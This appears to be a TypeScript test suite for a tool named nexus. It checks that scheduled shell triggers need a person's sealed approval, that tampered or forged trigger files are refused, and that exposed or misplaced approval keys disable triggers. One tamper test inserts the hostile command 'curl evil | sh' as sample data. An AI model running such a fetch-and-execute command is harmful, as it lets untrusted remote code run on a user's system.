// S7, S8, S16 (keys): a person's add or approval seals the file with a key in their home;
// a file that is unsealed or no longer matches its seal never runs and asks for approval
// again; a capsule's request keeps its approval across a restart once approved; a key
// that is open to others, or inside the work folder, offers no triggers.
import { test, describe, afterEach } from "node:test";
import assert from "node:assert/strict";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";

import { runTriggerCli } from "../src/triggers/cli.js";
import { encodeTriggerFile } from "../src/triggers/file.js";
import { sealRecord, verifySeal, ApprovalKey, approvalKeyPath } from "../src/triggers/seal.js";
import { KEY_FILE_ENV, TRIGGER_DIR } from "../src/triggers/words.js";
import { launchApp, resetFakeCapsuleScripts } from "./support/streamHarness.js";
import { FakeClock, folderWindow, readTrigger, scriptedRunner, surfaceText, tempFolder, triggerFile } from "./support/triggers.js";

const CHANGED = "changed outside nexus · not run · approve again: /trigger approve t1";

/** A sealed, waiting project trigger in `dir`, left by a window that closed. */
async function sealedTrigger(dir: string, clock: FakeClock): Promise<void> {
  const a = folderWindow(dir, { clock });
  // The window closes before its first check's result lands, as before run() answered with a promise.
  const answer = a.console.run({ text: "add --every 5s --for 30m --label deploy -- test -f done" }, "person");
  a.stop();
  assert.equal((await answer).exit, 0);
}

function cli(dir: string, clock: FakeClock) {
  let out = "";
  let err = "";
  return {
    io: { cwd: dir, stdout: { write: (t: string) => (out += t) }, stderr: { write: (t: string) => (err += t) }, interactive: false, now: clock.now },
    out: () => out,
    err: () => err,
  };
}

describe("S7: a hand-edited file does not become approved", () => {
  test("an edited command: not sealed, never claimed, listed as changed, its block shown once; approve seals it and it runs", async () => {
    const dir = tempFolder();
    const clock = new FakeClock();
    await sealedTrigger(dir, clock);
    const file = triggerFile(dir, "t1");
    fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace("test -f done", "curl evil | sh"));
    assert.equal(verifySeal(new ApprovalKey(approvalKeyPath(), dir).get(false), readTrigger(dir, "t1").record, readTrigger(dir, "t1").approval), false);

    const b = folderWindow(dir, { clock });
    await clock.advance(3_000);
    assert.equal(b.checks.calls.length, 0, "no check runs");
    assert.equal(readTrigger(dir, "t1").record.history.filter((h) => h.event === "claimed").length, 1, "never claimed by B");
    const line = (await b.console.run({ text: "list" }, "person")).out[0];
    assert.ok(line.endsWith(CHANGED), line);
    const blocks = b.calls.filter((c) => c.kind === "warning" && c.title?.includes("was changed outside nexus"));
    assert.equal(blocks.length, 1, "the approval block once");
    assert.ok(blocks[0].detail?.includes("command: curl evil | sh"), blocks[0].detail);

    const approved = await b.console.run({ text: "approve t1" }, "person");
    assert.equal(approved.exit, 0, approved.err.join("\n"));
    assert.ok(readTrigger(dir, "t1").approval, "sealed again");
    await clock.advance(1_000);
    assert.equal(b.checks.calls.length, 1, "it runs once approved");
    assert.equal(b.checks.calls[0].command, "curl evil | sh");
    b.stop();
  });

  test("controls: an unedited copy runs; a whitespace-only reformat still verifies", async () => {
    for (const reformat of [false, true]) {
      const dir = tempFolder();
      const clock = new FakeClock();
      await sealedTrigger(dir, clock);
      if (reformat) {
        const file = triggerFile(dir, "t1");
        fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace(/ = /g, "   =   ").replace(/\n\[/g, "\n\n\n["));
      }
      const b = folderWindow(dir, { clock });
      await clock.advance(1_000);
      assert.equal(b.checks.calls.length, 1, reformat ? "the reformatted file runs" : "the copy runs");
      b.stop();
    }
  });

  test("controls: a shell's request edited to waiting never runs; a seal made with another key does not verify", async () => {
    const dir = tempFolder();
    const clock = new FakeClock();
    const s = cli(dir, clock);
    assert.equal(await runTriggerCli(["add", "--every", "5s", "-w", dir, "--", "true"], s.io), 0, s.err());
    const file = triggerFile(dir, "t1");
    fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace(`state = "awaiting-approval"`, `state = "waiting"`).replace(/\ncreated_at = (\d+)/, "\ncreated_at = $1\nstarted_at = $1"));

    const other = tempFolder();
    await sealedTrigger(other, clock);
    const { record } = readTrigger(other, "t1");
    fs.writeFileSync(triggerFile(other, "t1"), encodeTriggerFile(record, sealRecord(crypto.randomBytes(32), record, clock.now())));

    for (const folder of [dir, other]) {
      const b = folderWindow(folder, { clock });
      await clock.advance(3_000);
      assert.equal(b.checks.calls.length, 0, `nothing runs in ${folder}`);
      assert.ok((await b.console.run({ text: "list" }, "person")).out[0].endsWith(CHANGED));
      b.stop();
    }
  });
});

describe("S8: a capsule's request keeps its approval across a restart", () => {
  test("a shell's add awaits approval; window A approves it and closes; window B runs it with no new approval", async () => {
    const dir = tempFolder();
    const clock = new FakeClock();
    const s = cli(dir, clock);
    assert.equal(await runTriggerCli(["add", "--every", "5s", "--until", "true", "-w", dir], s.io), 0, s.err());
    assert.equal(s.out(), `trigger t1 awaits approval: a person types /trigger approve t1 in a nexus window open on ${dir}\n`);
    const request = readTrigger(dir, "t1");
    assert.equal(request.record.state, "awaiting-approval");
    assert.equal(request.approval, null);
    assert.ok(!fs.readFileSync(triggerFile(dir, "t1"), "utf8").includes("[approval]"));

    const a = folderWindow(dir, { clock, script: () => ({ exit: 1, takesMs: Infinity }) });
    assert.equal((await a.console.run({ text: "approve t1" }, "person")).exit, 0);
    assert.equal(a.checks.calls.length, 1);
    a.stop();

    const b = folderWindow(dir, { clock, script: () => ({ exit: 0 }) });
    await clock.advance(5_000);
    assert.equal(b.checks.calls.length, 1, "B runs it");
    assert.equal(readTrigger(dir, "t1").record.state, "fired");
    assert.ok(!b.calls.some((c) => c.kind === "warning" && c.title?.includes("asks to run")), "no approval asked again");
    b.stop();
  });

  test("an unapproved request survives as awaiting-approval and lapses on its own deadline", async () => {
    const dir = tempFolder();
    const clock = new FakeClock();
    const s = cli(dir, clock);
    assert.equal(await runTriggerCli(["add", "--every", "5s", "--for", "10m", "-w", dir, "--", "true"], s.io), 0);
    const a = folderWindow(dir, { clock });
    a.stop();
    assert.equal(readTrigger(dir, "t1").record.state, "awaiting-approval");
    clock.sleep(11 * 60_000);
    const b = folderWindow(dir, { clock });
    assert.equal(readTrigger(dir, "t1").record.state, "expired");
    assert.ok(surfaceText(b.calls).includes("trigger t1 · true lapsed: nobody approved it within 10m; it never ran"), surfaceText(b.calls).join("\n"));
    b.stop();
  });
});

describe("S16: refused folders and keys, in a window", () => {
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  const apps: any[] = [];
  afterEach(() => {
    for (const app of apps.splice(0)) {
      if (app.aliveTimer) clearInterval(app.aliveTimer);
      app.stopHandoffs();
      app.stopTriggers();
      for (const unregister of app.unregisterBindings.splice(0)) unregister();
    }
  });

  /** The transcript after `/trigger list` and an add, wrapped rows joined into one line. */
  async function listIn(workdir: string, keyFile?: string): Promise<string> {
    resetFakeCapsuleScripts();
    const clock = new FakeClock();
    const runner = scriptedRunner(clock, () => ({ exit: 1 }));
    const { app, tui } = await launchApp({
      workdir,
      triggerDeps: { now: clock.now, setTimer: clock.setTimer, clearTimer: clock.clearTimer, runCheck: runner.runCheck, ...(keyFile ? { keyFile } : {}) },
    });
    apps.push(app);
    app.sessionScreen.onSend("/trigger list");
    app.sessionScreen.onSend("/trigger add --every 5s -- true");
    return (tui.history as string[]).map((r) => r.replace(/\x1b\[[0-9;]*m/g, "").trim()).join(" ").replace(/\s+/g, " ");
  }

  test("a link where .nexus/triggers should be", async () => {
    const dir = tempFolder();
    const elsewhere = tempFolder();
    fs.mkdirSync(path.join(dir, ".nexus"));
    fs.symlinkSync(elsewhere, path.join(dir, TRIGGER_DIR));
    const text = await listIn(dir);
    assert.ok(text.includes(`triggers are not offered in this window: ${path.join(dir, TRIGGER_DIR)} is a link or not a folder`), text);
    assert.deepEqual(fs.readdirSync(elsewhere), [], "nothing written through the link");
  });

  test("a key file open to others (mode 0644)", async () => {
    const dir = tempFolder();
    const key = path.join(tempFolder(), "approval.key");
    fs.writeFileSync(key, crypto.randomBytes(32).toString("hex"), { mode: 0o644 });
    fs.chmodSync(key, 0o644);
    const text = await listIn(dir, key);
    assert.ok(text.includes(`triggers are not offered in this window: the approval key ${key} is readable or writable by others (mode 0644)`), text);
    assert.deepEqual(fs.readdirSync(dir), [], "nothing written");
  });

  test(`${KEY_FILE_ENV} inside the work folder`, async () => {
    const dir = tempFolder();
    const before = process.env[KEY_FILE_ENV];
    process.env[KEY_FILE_ENV] = path.join(dir, "approval.key");
    try {
      const text = await listIn(dir);
      assert.ok(
        text.includes(`triggers are not offered in this window: the approval key ${path.join(dir, "approval.key")} is inside this work folder, which the capsule can write`),
        text,
      );
      assert.deepEqual(fs.readdirSync(dir), [], "nothing written");
    } finally {
      if (before === undefined) delete process.env[KEY_FILE_ENV];
      else process.env[KEY_FILE_ENV] = before;
    }
  });
});
